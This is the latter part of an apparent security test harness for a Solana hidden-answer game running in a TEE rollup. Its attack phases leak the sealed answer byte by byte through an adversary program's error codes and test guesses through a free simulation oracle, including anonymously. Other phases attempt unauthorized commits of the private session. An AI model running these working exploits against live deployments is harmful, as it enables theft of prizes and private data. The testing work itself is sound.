      && !Object.values(pdaSurface).some((row) => row.exists && (row.contains?.answer || row.contains?.wrong))
      && Object.values(teeSignaturesOnDevnet).every((value) => value === "not found"),
  };
  report.tests.G_vault_and_challenge = {
    expected: "vault still holds the prize under the vault authority; Challenge is still Active with no winner (no finalize in M3)",
    vaultAmount: afterL1Calls.vault.tokenAmount,
    vaultAuthority: afterL1Calls.vault.tokenAuthority,
    vaultDelegate: afterL1Calls.vault.tokenDelegate,
    vaultOwnerProgram: afterL1Calls.vault.owner,
    creatorTokens: afterL1Calls.creatorAta.tokenAmount,
    challengeStatus: afterL1Calls.challenge.challenge.status,
    challengeWinner: afterL1Calls.challenge.challenge.winner,
    pass: afterL1Calls.vault.tokenAmount === PRIZE.toString()
      && afterL1Calls.vault.tokenAuthority === state.addresses.vaultAuthority
      && afterL1Calls.vault.tokenDelegate === null
      && afterL1Calls.vault.owner === TOKEN_PROGRAM.toBase58()
      && afterL1Calls.creatorAta.tokenAmount === "0"
      && afterL1Calls.challenge.challenge.status === 1
      && afterL1Calls.challenge.challenge.winner === DEFAULT_KEY,
  };
  report.tests.G_l1_gate_on_settled_session = {
    expected: "gameplay instructions sent to L1 against the program-owned settled session are rejected by the Magic-context check",
    note: "Supplementary. M8 remains the milestone for the L1 gameplay gate.",
    submitGuess: { signature: l1Guess.signature, errorCode: l1Guess.errorCode, errorNumber: l1Guess.errorNumber },
    sanitize: { signature: l1Sanitize.signature, errorCode: l1Sanitize.errorCode, errorNumber: l1Sanitize.errorNumber },
    sealAnswer: { signature: l1Seal.signature, errorCode: l1Seal.errorCode, errorNumber: l1Seal.errorNumber },
    sessionUnchanged: afterL1Calls.session.dataHex === expected.toString("hex"),
    pass: gateRejected(l1Guess) && gateRejected(l1Sanitize) && gateRejected(l1Seal)
      && afterL1Calls.session.dataHex === expected.toString("hex"),
  };

  const results = Object.entries(report.tests).map(([name, test]) => ({ name, pass: Boolean(test.pass) }));
  report.results = results;
  report.verdict = results.every((entry) => entry.pass) ? "PASS" : "FAIL";
  report.phases.inspect = { finishedAt: new Date().toISOString() };
  flush();
  console.log(report.verdict);
  console.log(results.map((entry) => `${entry.pass ? "PASS" : "FAIL"} ${entry.name}`).join("\n"));
}

// ---------------------------------------------------------------- attack

const ADVERSARY = new PublicKey("A3Wi57UgCcKQn6hRckPEmXatpvUjJoFxbe94gDVLyBBv");

function readerIx(target, offset) {
  const data = Buffer.alloc(3);
  data.writeUInt16LE(offset, 1);
  return new TransactionInstruction({
    programId: ADVERSARY,
    keys: [{ pubkey: target, isSigner: false, isWritable: false }],
    data,
  });
}

function foreignCommitIx(mode, payer) {
  return new TransactionInstruction({
    programId: ADVERSARY,
    keys: [
      { pubkey: payer, isSigner: true, isWritable: true },
      { pubkey: MAGIC_CONTEXT, isSigner: false, isWritable: true },
      { pubkey: sessionKey(), isSigner: false, isWritable: mode === 2 },
      { pubkey: MAGIC_PROGRAM, isSigner: false, isWritable: false },
    ],
    data: Buffer.from([mode]),
  });
}

function customCode(row) {
  const code = row?.err?.InstructionError?.[1]?.Custom;
  return Number.isInteger(code) ? code : null;
}

/** Simulates four-byte reads until `length` bytes are recovered or a read stops returning a code. */
async function leakBytes(label, entry, feePayer, target, offset, length, compose = (ix) => [ix]) {
  const parts = [];
  for (let at = 0; at < length; at += 4) {
    const row = await teeSimulate(`${label} @${offset + at}`, entry, feePayer, compose(readerIx(target, offset + at)));
    const code = customCode(row);
    if (code === null) {
      return { recoveredHex: Buffer.concat(parts).toString("hex"), stoppedAt: offset + at, err: row.err ?? null, rpcError: row.rpcError ?? null };
    }
    const chunk = Buffer.alloc(4);
    chunk.writeUInt32LE(code);
    parts.push(chunk);
  }
  return { recoveredHex: Buffer.concat(parts).toString("hex"), stoppedAt: null };
}

async function attack() {
  const w = wallets();
  const list = await readers(w);
  const { answer, decoy } = markers();
  const session = sessionKey();
  const attacker = w.playerD;
  const who = list.playerD;
  report.adversaryProgram = ADVERSARY.toBase58();
  const hidden0 = await readAll("attack: session before", { playerD: who, bare: list.bare }, session, true);

  // 1. submit_guess and sanitize in one transaction. Sanitize needs a winner.
  const probe = (guess) => [guessIx(attacker.publicKey, guess), sanitizeIx(attacker.publicKey)];
  const candidates = [];
  for (let index = 0; index < 24; index += 1) candidates.push(index === 20 ? answer : randomBytes(32));
  const outcomes = [];
  let foundAt = null;
  for (let index = 0; index < candidates.length; index += 1) {
    const row = await teeSimulate(`attack oracle candidate ${index}`, who, attacker, probe(candidates[index]));
    outcomes.push({ index, err: row.err ?? null, rpcError: row.rpcError ?? null });
    if (!row.rpcError && row.err === null && foundAt === null) foundAt = index;
  }

  // Sent for real with preflight, twice. A recorded attempt would turn the second into AlreadyAttempted.
  const sentWrong1 = await teeSend("attack wrong guess bundled with sanitize, first send", who, attacker, probe(decoy), "NoWinner");
  await sleep(1200);
  const sentWrong2 = await teeSend("attack wrong guess bundled with sanitize, second send", who, attacker, probe(randomBytes(32)), "NoWinner");

  report.tests.oracle_guess_with_sanitize = {
    question: "Can a non-winner test a guess without spending an attempt?",
    candidates: candidates.length,
    answerPlacedAtIndex: 20,
    indexReportedByOracle: foundAt,
    outcomes,
    wrongSendsRejectedWithNoWinner: sentWrong1.pass && sentWrong2.pass,
    maxAttemptsInProgram: 16,
    exploitable: foundAt === 20
      && outcomes.filter((o) => o.index !== 20).every((o) => o.err?.InstructionError?.[0] === 1 && o.err?.InstructionError?.[1]?.Custom === ERR.NoWinner)
      && sentWrong1.pass && sentWrong2.pass,
  };
  flush();

  // 2. A program that owns nothing reads the account inside a transaction.
  const challenge = new PublicKey(state.addresses.challenge);
  const challengeInfo = await devnet.getAccountInfo(challenge, "confirmed");
  const control = await leakBytes("attack control: read public Challenge", who, attacker, challenge, 0, 8);
  const leaked = await leakBytes("attack read private answer", who, attacker, session, 81, 32);
  const leakedCreator = await leakBytes("attack read private creator field", who, attacker, session, 16, 8);
  let sent = null;
  if (leaked.recoveredHex.length >= 8) {
    // One real send, so the result does not rest on simulation alone.
    const built = await buildTeeTx(who, attacker, [readerIx(session, 81)]);
    let sendError = null;
    try {
      await who.connection.sendRawTransaction(built.tx.serialize(), { skipPreflight: true });
    } catch (error) {
      sendError = clean(error?.message || error).slice(0, 300);
    }
    let status = null;
    for (let look = 0; look < 15 && !status; look += 1) {
      await sleep(1000);
      const response = await rpc(who.url, "getSignatureStatuses", [[built.signature], { searchTransactionHistory: true }]);
      status = response?.result?.value?.[0] ?? null;
    }
    sent = { signature: built.signature, sendError, err: status?.err ?? null };
  }
  report.tests.foreign_program_read = {
    question: "Can a program other than the owner read a private Session and return its bytes to a non-member?",
    reader: attacker.publicKey.toBase58(),
    control: {
      note: "The same program reading an account that is public.",
      recoveredHex: control.recoveredHex,
      matches: challengeInfo ? control.recoveredHex === challengeInfo.data.subarray(0, 8).toString("hex") : null,
    },
    answer: {
      stoppedAt: leaked.stoppedAt,
      err: leaked.err ?? null,
      rpcError: leaked.rpcError ?? null,
      recoveredBytes: leaked.recoveredHex.length / 2,
      recoveredSha256: createHash("sha256").update(Buffer.from(leaked.recoveredHex, "hex")).digest("hex"),
      expectedSha256: createHash("sha256").update(answer).digest("hex"),
      matchesSealedAnswer: leaked.recoveredHex === answer.toString("hex"),
    },
    creatorField: {
      stoppedAt: leakedCreator.stoppedAt,
      matches: leakedCreator.recoveredHex === w.creator.publicKey.toBuffer().subarray(0, 8).toString("hex"),
    },
    realSend: sent,
    exploitable: leaked.recoveredHex === answer.toString("hex"),
  };
  flush();

  // 3. The same program asks the Magic program to commit a session it does not own. Simulated only.
  const commitSim = await teeSimulate("attack foreign commit of unsanitized session", who, attacker, [foreignCommitIx(1, attacker.publicKey)]);
  const commitUndelegateSim = await teeSimulate("attack foreign commit-and-undelegate of unsanitized session", who, attacker, [foreignCommitIx(2, attacker.publicKey)]);
  report.tests.foreign_program_commit = {
    question: "Can a program other than the owner schedule a commit of the unsanitized Session?",
    commit: { err: commitSim.err ?? null, rpcError: commitSim.rpcError ?? null, logs: commitSim.logs },
    commitAndUndelegate: { err: commitUndelegateSim.err ?? null, rpcError: commitUndelegateSim.rpcError ?? null, logs: commitUndelegateSim.logs },
    rejected: Boolean(commitSim.err || commitSim.rpcError) && Boolean(commitUndelegateSim.err || commitUndelegateSim.rpcError),
  };

  // 4. Does having the owner program in the same transaction lift the refusal?
  const mixes = {
    ownerInstructionFirst: (ix) => [guessIx(attacker.publicKey, decoy), ix],
    foreignInstructionFirst: (ix) => [ix, guessIx(attacker.publicKey, decoy)],
    ownerProgramOnlyListedAsAccount: (ix) => {
      ix.keys.push({ pubkey: PROGRAM_ID, isSigner: false, isWritable: false });
      return [ix];
    },
  };
  const mixed = {};
  for (const [name, compose] of Object.entries(mixes)) {
    const result = await leakBytes(`attack mixed read ${name}`, who, attacker, session, 81, 32, compose);
    mixed[name] = {
      recoveredBytes: result.recoveredHex.length / 2,
      matchesSealedAnswer: result.recoveredHex === answer.toString("hex"),
      stoppedAt: result.stoppedAt,
      err: result.err ?? null,
      rpcError: result.rpcError ?? null,
    };
  }
  for (const mode of [1, 2]) {
    const row = await teeSimulate(
      `attack mixed foreign commit mode ${mode}`,
      who, attacker, [guessIx(attacker.publicKey, decoy), foreignCommitIx(mode, attacker.publicKey)],
    );
    mixed[`foreignCommitMode${mode}WithOwnerInstruction`] = {
      err: row.err ?? null,
      rpcError: row.rpcError ?? null,
      logs: row.logs ?? null,
      rejected: Boolean(row.err || row.rpcError),
    };
  }
  report.tests.mixed_transaction = {
    question: "Does a transaction that also touches the owner program let a stranger read or commit the private Session?",
    results: mixed,
    exploitable: Object.values(mixed).some((item) => item.matchesSealedAnswer || item.rejected === false),
  };

  const hidden1 = await readAll("attack: session after", { playerD: who, bare: list.bare }, session, true);
  const l1 = await l1View("after_attack");
  report.tests.state_after_attack = {
    hiddenFromRpcBefore: hidden(hidden0, ["playerD", "bare"]),
    hiddenFromRpcAfter: hidden(hidden1, ["playerD", "bare"]),
    l1SessionOwner: l1.session.owner,
    l1SessionContains: l1.session.contains,
  };
  report.phases.attack = { finishedAt: new Date().toISOString() };
  flush();
  console.log("oracle exploitable:", report.tests.oracle_guess_with_sanitize.exploitable, "index", foundAt);
  console.log("foreign read exploitable:", report.tests.foreign_program_read.exploitable, JSON.stringify(report.tests.foreign_program_read.answer));
  console.log("foreign commit rejected:", report.tests.foreign_program_commit.rejected);
  console.log("mixed exploitable:", report.tests.mixed_transaction.exploitable, JSON.stringify(mixed, null, 1));
}

// ---------------------------------------------------------------- other RPC surfaces

function openSocket(entry, subscriptions) {
  const url = entry.url.replace(/^https/, "wss");
  const state_ = { reader: entry.name, opened: false, errors: [], subscribed: {}, notifications: [] };
  const socket = new WebSocket(url);
  const pending = new Map();
  const bySubscription = new Map();
  socket.addEventListener("open", () => {
    state_.opened = true;
    subscriptions.forEach(([name, method, params], index) => {
      pending.set(index + 1, name);
      socket.send(JSON.stringify({ jsonrpc: "2.0", id: index + 1, method, params }));
    });
  });
  socket.addEventListener("message", (event) => {
    const message = JSON.parse(String(event.data));
    if (message.id !== undefined) {
      const name = pending.get(message.id);
      if (message.error) state_.subscribed[name] = { ok: false, error: clean(message.error.message || JSON.stringify(message.error)).slice(0, 160) };
      else {
        state_.subscribed[name] = { ok: true };
        bySubscription.set(message.result, name);
      }
      return;
    }
    const name = bySubscription.get(message.params?.subscription) || message.method;
    const text = JSON.stringify(message.params?.result ?? null);
    let found = scanText(text);
    for (const match of text.matchAll(/"([A-Za-z0-9+/]{80,}={0,2})"/g)) {
      found = merge(found, scanBytes(Buffer.from(match[1], "base64")));
    }
    state_.notifications.push({ name, at: new Date().toISOString(), stage: report.stage || null, bytes: text.length, contains: found, preview: text.slice(0, 220) });
  });
  socket.addEventListener("error", (event) => state_.errors.push(clean(event.message || "socket error").slice(0, 160)));
  return { socket, state: state_ };
}

function summarise(socketState) {
  const counts = {};
  for (const item of socketState.notifications) {
    const key = `${item.name}@${item.stage}`;
    counts[key] = counts[key] || { count: 0, answer: false, wrong: false };
    counts[key].count += 1;
    counts[key].answer ||= item.contains.answer;
    counts[key].wrong ||= item.contains.wrong;
  }
  return counts;
}

async function surfaces() {
  const w = wallets();
  const list = await readers(w);
  const { answer, wrong, decoy } = markers();
  const session = sessionKey();
  report.tee = report.tee || { url: TEE };
  report.tee.integrity = await teeIntegrity();
  if (!report.tee.integrity.ok) throw new Error("TEE quote verification failed");

  const subscriptions = [
    ["account", "accountSubscribe", [session.toBase58(), { encoding: "base64", commitment: "confirmed" }]],
    ["program", "programSubscribe", [PROGRAM_ID.toBase58(), { encoding: "base64", commitment: "confirmed" }]],
    ["logsMentions", "logsSubscribe", [{ mentions: [session.toBase58()] }, { commitment: "confirmed" }]],
    ["logsAll", "logsSubscribe", ["all", { commitment: "confirmed" }]],
  ];
  const stage = async (name) => {
    await sleep(2500);
    report.stage = name;
    flush();
  };

  report.stage = "beforePermission";
  const early = [list.observer, list.bare, list.playerB].map((entry) => openSocket(entry, subscriptions));
  await sleep(3000);

  await stage("initPermission");
  await teeSend("S1 init_permission (subscribers already connected)", list.creator, w.creator, [permissionIx("init_permission", w.creator.publicKey)], "ok");
  await stage("setPrivate");
  await teeSend("S2 set_private", list.creator, w.creator, [permissionIx("set_private", w.creator.publicKey)], "ok");
  await sleep(2000);
  report.stage = "afterPrivate";
  const late = [list.observer, list.bare, list.playerB, list.creator].map((entry) => openSocket(entry, subscriptions));
  await stage("seal");
  const sealed = await teeSend("S3 seal", list.creator, w.creator, [sealIx(w.creator.publicKey, answer)], "ok");
  await stage("wrongGuess");
  await teeSend("S4 wrong guess by player A", list.playerA, w.playerA, [guessIx(w.playerA.publicKey, wrong)], "ok");
  await stage("rightGuess");
  const right = await teeSend("S5 matching guess by player C", list.playerC, w.playerC, [guessIx(w.playerC.publicKey, answer)], "ok");
  await sleep(5000);

  report.subscriptions = { openedBeforePermission: {}, openedAfterPrivate: {} };
  for (const [group, sockets] of [["openedBeforePermission", early], ["openedAfterPrivate", late]]) {
    for (const { socket, state: socketState } of sockets) {
      socket.close();
      report.subscriptions[group][socketState.reader] = {
        opened: socketState.opened,
        subscribed: socketState.subscribed,
        errors: socketState.errors,
        notifications: summarise(socketState),
        sample: socketState.notifications.slice(0, 12),
      };
    }
  }
  flush();

  // Pull surfaces, read while the session is private and sealed.
  const pulls = {};
  for (const name of ["bare", "observer", "playerB", "playerD", "creator"]) {
    const entry = list[name];
    const calls = {
      getMultipleAccounts: [[session.toBase58()], { encoding: "base64" }],
      getProgramAccounts: [PROGRAM_ID.toBase58(), { encoding: "base64" }],
    };
    if (sealed.slot) calls.getBlockSeal = [sealed.slot, { encoding: "json", transactionDetails: "full", maxSupportedTransactionVersion: 1, rewards: false }];
    if (right.slot) calls.getBlockGuess = [right.slot, { encoding: "json", transactionDetails: "full", maxSupportedTransactionVersion: 1, rewards: false }];
    pulls[name] = {};
    for (const [label, params] of Object.entries(calls)) {
      const method = label.startsWith("getBlock") ? "getBlock" : label;
      const response = await rpc(entry.url, method, params);
      if (response?.error) {
        pulls[name][label] = { error: clean(response.error.message || JSON.stringify(response.error)).slice(0, 200) };
        continue;
      }
      const text = JSON.stringify(response?.result ?? null);
      let found = scanText(text);
      for (const match of text.matchAll(/"([1-9A-HJ-NP-Za-km-z]{43,}|[A-Za-z0-9+/]{80,}={0,2})"/g)) {
        try {
          found = merge(found, scanBytes(bs58.decode(match[1])));
        } catch {
          found = merge(found, scanBytes(Buffer.from(match[1], "base64")));
        }
      }
      const result = response?.result;
      pulls[name][label] = {
        bytes: text.length,
        items: Array.isArray(result) ? result.length : result?.value?.filter?.(Boolean).length ?? result?.transactions?.length ?? null,
        listsSession: text.includes(session.toBase58()),
        contains: found,
      };
    }
  }
  report.pulls = pulls;
  flush();

  // simulateTransaction can be asked to hand back accounts as they stand after the run.
  const simulate = async (label, entry, signer, sigVerify) => {
    const built = await buildTeeTx(entry, signer, [guessIx(signer.publicKey, randomBytes(32))]);
    const response = await rpc(entry.url, "simulateTransaction", [
      built.tx.serialize().toString("base64"),
      {
        encoding: "base64",
        sigVerify,
        replaceRecentBlockhash: !sigVerify,
        commitment: "confirmed",
        innerInstructions: true,
        accounts: { encoding: "base64", addresses: [session.toBase58(), permissionKey().toBase58()] },
      },
    ]);
    if (response?.error) return { label, sigVerify, rpcError: clean(response.error.message || JSON.stringify(response.error)).slice(0, 200) };
    const value = response?.result?.value || {};
    const accounts = (value.accounts || []).map((account) => {
      if (!account) return null;
      const data = Buffer.from(account.data[0], "base64");
      return { dataLength: data.length, contains: scanBytes(data) };
    });
    return { label, sigVerify, err: value.err ?? null, logs: value.logs ?? null, unitsConsumed: value.unitsConsumed ?? null, accounts };
  };
  report.simulatedAccounts = [
    await simulate("player D, signed", list.playerD, w.playerD, true),
    await simulate("no token, signed", list.bare, w.playerD, true),
    await simulate("no token, signature not checked", list.bare, w.playerD, false),
  ];

  // The guess-plus-sanitize oracle with no auth token at all. A winner exists now,
  // so this only records whether the call is served.
  report.anonymousOracle = [];
  for (const sigVerify of [true, false]) {
    const built = await buildTeeTx(list.bare, w.playerD, [guessIx(w.playerD.publicKey, decoy), sanitizeIx(w.playerD.publicKey)]);
    const response = await rpc(TEE, "simulateTransaction", [
      built.tx.serialize().toString("base64"),
      { encoding: "base64", sigVerify, replaceRecentBlockhash: !sigVerify, commitment: "confirmed" },
    ]);
    report.anonymousOracle.push({
      sigVerify,
      rpcError: response?.error ? clean(response.error.message || JSON.stringify(response.error)).slice(0, 200) : null,
      err: response?.result?.value?.err ?? null,
    });
  }

  const leakedByPush = Object.values(report.subscriptions).some((group) =>
    Object.values(group).some((socketState) => Object.values(socketState.notifications).some((row) => row.answer || row.wrong)));
  const leakedByPull = Object.values(pulls).some((calls) => Object.values(calls).some((row) => row.contains?.answer || row.contains?.wrong));
  const leakedBySimulation = report.simulatedAccounts.some((row) => (row.accounts || []).some((account) => account?.contains?.answer || account?.contains?.wrong));
  report.tests.other_rpc_surfaces = {
    expected: "no marker over websocket subscriptions, bulk reads, block reads, or post-simulation account state",
    leakedByPush,
    leakedByPull,
    leakedBySimulation,
    pass: !leakedByPush && !leakedByPull && !leakedBySimulation,
  };
  report.phases.surfaces = { finishedAt: new Date().toISOString() };
  flush();
  console.log(JSON.stringify(report.tests.other_rpc_surfaces));
  console.log("SUBS", JSON.stringify(Object.fromEntries(Object.entries(report.subscriptions).map(([group, readers_]) => [group, Object.fromEntries(Object.entries(readers_).map(([name, row]) => [name, { ok: Object.entries(row.subscribed).map(([k, v]) => `${k}:${v.ok ? "ok" : v.error}`), got: row.notifications }]))])), null, 1));
  console.log("PULLS", JSON.stringify(pulls));
  console.log("SIMACC", JSON.stringify(report.simulatedAccounts));
  console.log("ANON", JSON.stringify(report.anonymousOracle));
}

// ---------------------------------------------------------------- anonymous caller and direct Magic calls

async function simulateUnsigned(connectionUrl, payerKey, ixs) {
  const tx = new Transaction().add(...ixs);
  tx.feePayer = payerKey;
  tx.recentBlockhash = PublicKey.default.toBase58();
  const wire = tx.serialize({ requireAllSignatures: false, verifySignatures: false });
  const response = await rpc(connectionUrl, "simulateTransaction", [
    wire.toString("base64"),
    { encoding: "base64", sigVerify: false, replaceRecentBlockhash: true, commitment: "confirmed" },
  ]);
  return {
    rpcError: response?.error ? clean(response.error.message || JSON.stringify(response.error)).slice(0, 200) : null,
    err: response?.result?.value?.err ?? null,
  };
}

/** Hand-encoded `MagicBlockInstruction::ScheduleIntentBundle` for one account at index 2. */
function intentBundleData(slot) {
  const u32 = (v) => { const b = Buffer.alloc(4); b.writeUInt32LE(v); return b; };
  const commitType = Buffer.concat([u32(0), u64(1), Buffer.from([2])]);
  const options = [
    slot === "commit" ? Buffer.concat([Buffer.from([1]), commitType]) : Buffer.from([0]),
    slot === "commitAndUndelegate" ? Buffer.concat([Buffer.from([1]), commitType, u32(0)]) : Buffer.from([0]),
    slot === "commitFinalize" ? Buffer.concat([Buffer.from([1]), commitType]) : Buffer.from([0]),
    slot === "commitFinalizeAndUndelegate" ? Buffer.concat([Buffer.from([1]), commitType, u32(0)]) : Buffer.from([0]),
  ];
  return Buffer.concat([u32(11), ...options, u64(0)]);
}

async function anon() {
  const w = wallets();
  const list = await readers(w);
  const { answer } = markers();

  // 1. No token, no wallet, no signature, no funds.
  const stranger = Keypair.generate().publicKey;
  const bundle = (guess) => [guessIx(stranger, guess), sanitizeIx(stranger)];
  const trials = [];
  for (let index = 0; index < 6; index += 1) {
    const isAnswer = index === 4;
    const result = await simulateUnsigned(TEE, stranger, bundle(isAnswer ? answer : randomBytes(32)));
    trials.push({ index, isAnswer, ...result });
  }
  const started = Date.now();
  const sample = 50;
  let served = 0;
  for (let index = 0; index < sample; index += 1) {
    const result = await simulateUnsigned(TEE, stranger, bundle(randomBytes(32)));
    if (!result.rpcError && result.err?.InstructionError?.[1]?.Custom === ERR.NoWinner) served += 1;
  }
  const elapsedMs = Date.now() - started;
  report.tests.anonymous_oracle = {
    question: "Can a caller with no token, wallet, signature, or funds test guesses?",
    pubkeyUsed: stranger.toBase58(),
    trials,
    rate: { sent: sample, answeredWithNoWinner: served, elapsedMs, perSecondSequential: Number((served / (elapsedMs / 1000)).toFixed(1)) },
    exploitable: trials.every((t) => (t.isAnswer
      ? !t.rpcError && t.err === null
      : t.err?.InstructionError?.[1]?.Custom === ERR.NoWinner)),
  };
  flush();

  // 2. A non-member calls the Magic program directly to get the unsanitized Session onto L1.
  const attacker = w.playerD;
  const direct = (data) => new TransactionInstruction({
    programId: MAGIC_PROGRAM,
    keys: [
      { pubkey: attacker.publicKey, isSigner: true, isWritable: true },
      { pubkey: MAGIC_CONTEXT, isSigner: false, isWritable: true },
      { pubkey: sessionKey(), isSigner: false, isWritable: true },
    ],
    data,
  });
  const variants = {
    scheduleCommit: Buffer.from([1, 0, 0, 0]),
    scheduleCommitAndUndelegate: Buffer.from([2, 0, 0, 0]),
    bundleCommit: intentBundleData("commit"),
    bundleCommitAndUndelegate: intentBundleData("commitAndUndelegate"),
    bundleCommitFinalize: intentBundleData("commitFinalize"),
    bundleCommitFinalizeAndUndelegate: intentBundleData("commitFinalizeAndUndelegate"),
  };
  const before = await l1View("anon_before_direct_calls");
  const results = {};
  for (const [name, data] of Object.entries(variants)) {
    const sim = await teeSimulate(`direct ${name} (simulated)`, list.playerD, attacker, [direct(data)]);
    const built = await buildTeeTx(list.playerD, attacker, [direct(data)]);
    let sendError = null;
    try {
      await list.playerD.connection.sendRawTransaction(built.tx.serialize(), { skipPreflight: true });
    } catch (error) {
      sendError = clean(error?.message || error).slice(0, 200);
    }
    let status = null;
    for (let look = 0; look < 10 && !status && !sendError; look += 1) {
      await sleep(800);
      const response = await rpc(list.playerD.url, "getSignatureStatuses", [[built.signature], { searchTransactionHistory: true }]);
      status = response?.result?.value?.[0] ?? null;
    }
    results[name] = {
      dataHex: data.toString("hex"),
      simulatedErr: sim.err ?? null,
      simulatedRpcError: sim.rpcError ?? null,
      signature: built.signature,
      sendError,
      landedStatusFound: Boolean(status),
      landedErr: status?.err ?? null,
      accepted: Boolean(status) && status.err === null,
    };
    console.log("DIRECT", name, JSON.stringify(results[name].landedErr), sendError || "");
  }
  await sleep(20000);
  const after = await l1View("anon_after_direct_calls");
  report.tests.direct_magic_commit = {
    question: "Can a non-member commit the unsanitized Session by calling the Magic program directly?",
    results,
    l1OwnerBefore: before.session.owner,
    l1OwnerAfter: after.session.owner,
    l1BytesChanged: before.session.dataHex !== after.session.dataHex,
    l1ContainsAfter: after.session.contains,
    anyAccepted: Object.values(results).some((r) => r.accepted),
  };
  report.phases.anon = { finishedAt: new Date().toISOString() };
  flush();
  console.log("ANON", JSON.stringify(report.tests.anonymous_oracle));
  console.log("DIRECT accepted:", report.tests.direct_magic_commit.anyAccepted, "L1 changed:", report.tests.direct_magic_commit.l1BytesChanged, after.session.owner, JSON.stringify(after.session.contains));
}

async function followup() {
  const w = wallets();
  const list = await readers(w);
  const session = sessionKey();

  // Blocks that hold the seal and the two guesses.
  const wanted = ["S3 seal", "S4 wrong guess by player A", "S5 matching guess by player C"];
  const blocks = {};
  for (const label of wanted) {
    const step = report.steps.find((item) => item.label === label);
    const statuses = await rpc(list.creator.url, "getSignatureStatuses", [[step.signature], { searchTransactionHistory: true }]);
    const slot = statuses?.result?.value?.[0]?.slot ?? null;
    blocks[label] = { signature: step.signature, slot, readers: {} };
    if (slot === null) continue;
    for (const name of ["bare", "observer", "playerB", "playerD", "creator"]) {
      const response = await rpc(list[name].url, "getBlock", [slot, { encoding: "json", transactionDetails: "full", maxSupportedTransactionVersion: 1, rewards: false }]);
      if (response?.error) {
        blocks[label].readers[name] = { error: clean(response.error.message || JSON.stringify(response.error)).slice(0, 200) };
        continue;
      }
      const transactions = response?.result?.transactions || [];
      const mine = transactions.find((item) => item.transaction?.signatures?.[0] === step.signature);
      let found = scanText(JSON.stringify(response?.result ?? null));
      for (const item of transactions) found = merge(found, scanTransaction(item).found);
      blocks[label].readers[name] = {
        transactions: transactions.length,
        includesSignature: Boolean(mine),
        instructionsShown: mine ? mine.transaction.message.instructions.length : null,
        accountKeysShown: mine ? mine.transaction.message.accountKeys.length : null,
        contains: found,
      };
    }
  }
  report.blocks = blocks;
  flush();

  const programAccounts = await rpc(list.playerD.url, "getProgramAccounts", [PROGRAM_ID.toBase58(), { encoding: "base64" }]);
  report.programAccounts = (programAccounts?.result || []).map((item) => ({
    pubkey: item.pubkey,
    isThisSession: item.pubkey === session.toBase58(),
    dataLength: Buffer.from(item.account.data[0], "base64").length,
    discriminatorIsSession: Buffer.from(item.account.data[0], "base64").subarray(0, 8).equals(SESSION_DISCRIMINATOR),
    contains: scanBytes(Buffer.from(item.account.data[0], "base64")),
  }));
  flush();

  // Does the TEE hand back post-simulation accounts at all? Ask for a public one.
  const built = await buildTeeTx(list.playerD, w.playerD, [readerIx(new PublicKey(state.addresses.challenge), 0)]);
  const control = await rpc(list.playerD.url, "simulateTransaction", [
    built.tx.serialize().toString("base64"),
    { encoding: "base64", sigVerify: true, commitment: "confirmed", accounts: { encoding: "base64", addresses: [state.addresses.challenge] } },
  ]);
  report.simulateAccountsControl = {
    note: "Same request shape as the private-session probe, for a public account.",
    returned: (control?.result?.value?.accounts || []).map((a) => (a ? Buffer.from(a.data[0], "base64").length : null)),
    rpcError: control?.error ? clean(control.error.message || "").slice(0, 200) : null,
  };
  report.phases.followup = { finishedAt: new Date().toISOString() };
  flush();
  console.log("BLOCKS", JSON.stringify(blocks));
  console.log("GPA", JSON.stringify(report.programAccounts));
  console.log("CONTROL", JSON.stringify(report.simulateAccountsControl));
}

const phases = { setup, privacy, seal, guess, sanitize, undelegate, inspect, attack, surfaces, anon, followup };
const phase = process.argv[2];
if (!phases[phase]) {
  console.error(`usage: node client/run.mjs <${Object.keys(phases).join("|")}>`);
  process.exit(2);
}
if (report.phases[phase] && !process.argv.includes("--again")) {
  console.error(`phase ${phase} already ran. Pass --again only if it is safe to repeat.`);
  process.exit(2);
}
phases[phase]().catch((error) => {
  report.fatal = report.fatal || [];
  report.fatal.push({ phase, at: new Date().toISOString(), message: clean(error?.stack || error).slice(0, 2000) });
  flush();
  console.error(clean(error?.stack || error));
  process.exit(1);
});
